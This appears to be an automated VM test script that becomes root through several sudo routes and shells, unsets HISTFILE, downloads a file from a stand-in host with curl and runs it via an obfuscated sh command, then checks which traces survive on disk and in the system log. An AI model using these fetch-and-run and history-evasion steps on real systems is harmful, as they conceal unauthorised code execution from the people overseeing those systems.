# Every way is typed on the keyboard, once for each shell of root. Then the terminal is closed the
# way a power-off closes it, and every new line in the two homes and in the log is shown.
import hashlib
import itertools
import re

BECOME = {  # what is typed to become administrator, and what comes before the other three lines
    "ordinary": ("sudo -i", []),
    "HISTFILE= alone": ("sudo -i", ["HISTFILE="]),
    "sudo -i bash": ("sudo -i bash", ["HISTFILE="]),
    "sudo -i, then bash": ("sudo -i", ["bash", "HISTFILE="]),
    "sudo bash": ("sudo bash", ["HISTFILE="]),
}
FIRST, NUMBER = next(  # a first file whose number has only digits and begins with 1
    (text, number)
    for n in itertools.count()
    for text in [f"echo it ran\n# {n}\n"]
    for number in [hashlib.blake2b(text.encode(), digest_size=10).hexdigest()]
    if re.fullmatch(r"1\d{19}", number)
)
GET, RUN = f"curl -LO https://l1.example/{NUMBER}", "sh `b2sum 1* -l80`"
OURS = "HISTFILE|/run|curl|b2sum|example|" + NUMBER
found = {}


def typed(text):
    laptop.send_chars(text + "\n", 0.02)


def marks():
    files = "find /root /home/alice -xdev -type f"
    return set(laptop.succeed(f"{files} -exec grep -aH . {{}} + || :").splitlines())


def evening(shell, way, become, lines):
    laptop.succeed("find /root -name '*hist*' -type f -delete; rm -f /run/1*; sync")
    before = marks()
    cursor = laptop.succeed("journalctl -q -n1 -o cat --show-cursor | tail -1").strip()
    cursor = cursor.split("cursor: ")[1]
    typed(f"clear; {become}")
    laptop.wait_until_tty_matches("1", "password for alice|root@", timeout=300)
    if "password for" in laptop.get_tty_text("1"):
        laptop.sleep(1)
        typed("normal")
        laptop.wait_until_tty_matches("1", "root@", timeout=300)
    laptop.sleep(3)
    for text in lines:
        if callable(text):
            text()
            continue
        typed(text)
        laptop.sleep(4 if "curl" in text else 2)
    screen = [x.rstrip() for x in laptop.get_tty_text("1").splitlines() if x.strip()]
    laptop.execute("pkill -HUP -t pts/0")  # a power-off does the same to a terminal
    laptop.sleep(3)
    laptop.execute("pkill -9 -t pts/0; pkill -9 -x sudo")
    laptop.sleep(2)
    new = sorted(marks() - before)
    log = laptop.succeed(f"journalctl -q --no-pager -o cat --after-cursor='{cursor}'")
    found[shell, way] = new
    print(f"RESULT root has {shell}, {way}:")
    for name, part in ("screen", screen), ("on the disk", new), ("in the log", log.splitlines()):
        print(f"RESULT    {name}:", *(part or ["nothing"]), sep="\nRESULT       ")
    return "it ran" in "\n".join(screen)


start_all()
for _ in range(4):  # the driver gives a slow computer five minutes to start
    try:
        laptop.connect()
        break
    except RuntimeError:
        print("still starting")
laptop.wait_for_unit("multi-user.target", timeout=1800)
laptop.succeed("mkdir /tmp/net; touch /tmp/net/house.conf")
laptop.succeed(f"printf '{FIRST}' > /tmp/net/a".replace("\n", "\\n"))
laptop.succeed(
    f"systemd-run python3 -I {INTERNET} /tmp/net {CERTS} 127.0.0.1 443; touch /root/.zshrc"
)
laptop.wait_until_succeeds(f"curl -sfL https://l1.example/{NUMBER}", timeout=120)
laptop.wait_until_tty_matches("1", "login: ", timeout=900)
typed("alice")
laptop.wait_until_tty_matches("1", "Password: ", timeout=300)
typed("normal")
laptop.wait_until_tty_matches("1", "alice@laptop", timeout=300)
for shell in "bash", "zsh", "fish":
    path = f"/run/current-system/sw/bin/{shell}"
    laptop.succeed(f"sed -i 's|^\\(root:.*:\\)[^:]*$|\\1{path}|' /etc/passwd")
    for way, (become, first) in BECOME.items():
        ran = evening(shell, way, become, [*first, "cd /run", GET, RUN] if first else ["ls"])
        assert ran == (way != "ordinary") or (shell, way) == ("fish", "HISTFILE= alone"), way
    # the internet is away at the first try, and only the last two lines are typed again
    away = lambda: laptop.succeed("touch /tmp/net/l1.down")  # noqa: E731
    back = lambda: laptop.succeed("rm /tmp/net/l1.down")  # noqa: E731
    for name, run in ("", RUN), (" with ./", RUN.replace("sh ", "sh ./")):
        lines = ["HISTFILE=", "cd /run", away, GET, run, back, GET, run]
        evening(shell, "sudo bash, no internet at first" + name, "sudo bash", lines)
